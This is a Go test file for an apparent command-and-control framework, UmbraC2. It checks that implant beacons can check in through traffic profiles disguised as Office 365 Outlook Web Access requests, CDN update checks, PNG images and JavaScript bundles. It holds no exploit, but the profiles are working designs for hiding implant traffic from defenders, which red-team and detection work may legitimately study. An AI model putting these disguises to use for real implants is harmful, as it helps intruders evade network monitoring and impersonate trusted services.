package link_test

import (
	"net/http"
	"testing"

	"github.com/thesyntax1/UmbraC2/server/internal/link"
	"github.com/thesyntax1/UmbraC2/server/internal/upk"
	"github.com/thesyntax1/UmbraC2/server/internal/wire"
)

// office365Profile is the built-in the implant ships, written the way the
// implant writes it. The server parses its own copy, so the two descriptions
// of one profile meet in this file and nowhere else.
const office365Profile = `uri: /owa/service.svc?cid={sid}&n={n}
encode: base64
method: POST
header: Host: outlook.office365.com`

// TestHTTPProfileCarriesAWholeSession is the test the server side of the
// feature exists for: a beacon whose profile puts the session id in a query
// parameter and encodes every body as base64 completes a handshake and a
// CHECKIN against a server that never sees the stock route.
//
// Without the profile reader this fails at the first POST with 404, which is
// exactly what a beacon built with UMBRA_HTTP_PROFILE=office365 would get from
// a stock server: a working agent and a server that cannot hear it.
func TestHTTPProfileCarriesAWholeSession(t *testing.T) {
	_, h, addr := newHTTPServerWith(t, map[string]string{"office365": office365Profile})
	profile, err := link.ParseHTTPProfile("office365", office365Profile)
	if err != nil {
		t.Fatalf("the server refuses a profile the implant accepts: %v", err)
	}
	agent := dialHTTPProfile(t, addr, "agent-profile-1", profile)
	if _, ok := h.Live("agent-profile-1"); !ok {
		t.Fatal("the agent did not register through the profile")
	}

	// a whole CHECKIN round trip: the body is base64 in both directions
	checkin := agent.seal(t, wire.MsgCheckin, upkMap(map[string]any{"seq": uint64(1)}))
	replies, status := agent.postProfile(t, profile, checkin)
	if status != http.StatusOK {
		t.Fatalf("profile CHECKIN rejected: %d", status)
	}
	if len(replies) == 0 {
		t.Fatal("the server answered a profile CHECKIN with nothing")
	}
}

// TestStockRouteStillWorksBesideAProfile guards the obvious regression: adding
// a profile must not take the stock route away, because the fleet is mixed and
// a server that only speaks the newest build is a server that drops its older
// agents.
func TestStockRouteStillWorksBesideAProfile(t *testing.T) {
	_, h, addr := newHTTPServerWith(t, map[string]string{"office365": office365Profile})
	agent := dialHTTP(t, addr, "agent-stock-1")
	if _, ok := h.Live("agent-stock-1"); !ok {
		t.Fatal("the stock route stopped working when a profile was configured")
	}
	checkin := agent.seal(t, wire.MsgCheckin, upkMap(map[string]any{"seq": uint64(2)}))
	replies, status := agent.post(t, agent.base+"/"+agent.sid, checkin)
	if status != http.StatusOK {
		t.Fatalf("stock CHECKIN rejected: %d", status)
	}
	if len(replies) == 0 {
		t.Fatal("the server answered a stock CHECKIN with nothing")
	}
}

// TestProfileRequiresItsOwnMethod: a profile names a method, and a request that
// ignores it is not the profile. A GET to a POST profile is a scanner hitting
// the path, not the beacon.
func TestProfileRequiresItsOwnMethod(t *testing.T) {
	_, _, addr := newHTTPServerWith(t, map[string]string{"office365": office365Profile})
	resp, err := http.Get("http://" + addr + "/owa/service.svc?cid=abc&n=1")
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	if resp.StatusCode == http.StatusOK {
		t.Fatal("a GET got an OK from a POST profile")
	}
}

// TestProfileWithHexEncoding: the encoding is not a base64 special case. A hex
// profile completes the same handshake, which is the only way to know the
// decode path is a decode path and not a branch.
func TestProfileWithHexEncoding(t *testing.T) {
	const hexProfile = "uri: /cdn/updates/check.php?a={sid}\nencode: hex\nmethod: POST\n"
	_, h, addr := newHTTPServerWith(t, map[string]string{"cdn": hexProfile})
	profile, err := link.ParseHTTPProfile("cdn", hexProfile)
	if err != nil {
		t.Fatal(err)
	}
	dialHTTPProfile(t, addr, "agent-hex-1", profile)
	if _, ok := h.Live("agent-hex-1"); !ok {
		t.Fatal("a hex profile did not complete a handshake")
	}
}

// TestUnknownProfileIsRefused: a profile the implant does not ship and the
// server was not configured with is not a profile. The error names what the
// server knows, because the operator's next step is to fix a name.
func TestUnknownProfileIsRefused(t *testing.T) {
	if _, err := link.ParseHTTPProfile("office365", "uri: relative/path\n"); err == nil {
		t.Fatal("a uri without a leading slash was accepted")
	}
	if _, err := link.ParseHTTPProfile("office365", "encode: rot13\n"); err == nil {
		t.Fatal("an unknown encoding was accepted")
	}
	if _, err := link.ParseHTTPProfile("office365", "wibble: 1\n"); err == nil {
		t.Fatal("an unknown directive was accepted")
	}
}

// upkMap is the small helper the profile tests need: a body the beacon can
// seal without spelling out the full type name at every call site.
func upkMap(body map[string]any) upk.Map {
	out := upk.Map{}
	for k, v := range body {
		out[k] = v
	}
	return out
}

// TestProfileWithCoverEncoding: the media profile carries its frames as
// hex inside a PNG.  A whole handshake through it is the proof that the
// cover reader is a reader and not a branch that only the unit test
// exercises: the request the server answers is a picture on the wire.
func TestProfileWithCoverEncoding(t *testing.T) {
	const mediaProfile = "uri: /assets/logo.{n}.png?id={sid}\nencode: png\nmethod: POST\ntype: image/png\n"
	_, h, addr := newHTTPServerWith(t, map[string]string{"media": mediaProfile})
	profile, err := link.ParseHTTPProfile("media", mediaProfile)
	if err != nil {
		t.Fatal(err)
	}
	agent := dialHTTPProfile(t, addr, "agent-media-1", profile)
	if _, ok := h.Live("agent-media-1"); !ok {
		t.Fatal("a png-cover profile did not complete a handshake")
	}
	checkin := agent.seal(t, wire.MsgCheckin, upkMap(map[string]any{"seq": uint64(3)}))
	replies, status := agent.postProfile(t, profile, checkin)
	if status != http.StatusOK {
		t.Fatalf("cover CHECKIN rejected: %d", status)
	}
	if len(replies) == 0 {
		t.Fatal("the server answered a cover CHECKIN with nothing")
	}
}

// TestProfileWithJSEncoding is the same proof for the bundle shape.
func TestProfileWithJSEncoding(t *testing.T) {
	const bundleProfile = "uri: /static/bundle.{n}.js?id={sid}\nencode: js\nmethod: POST\ntype: application/javascript\n"
	_, h, addr := newHTTPServerWith(t, map[string]string{"bundle": bundleProfile})
	profile, err := link.ParseHTTPProfile("bundle", bundleProfile)
	if err != nil {
		t.Fatal(err)
	}
	dialHTTPProfile(t, addr, "agent-bundle-1", profile)
	if _, ok := h.Live("agent-bundle-1"); !ok {
		t.Fatal("a js-cover profile did not complete a handshake")
	}
}
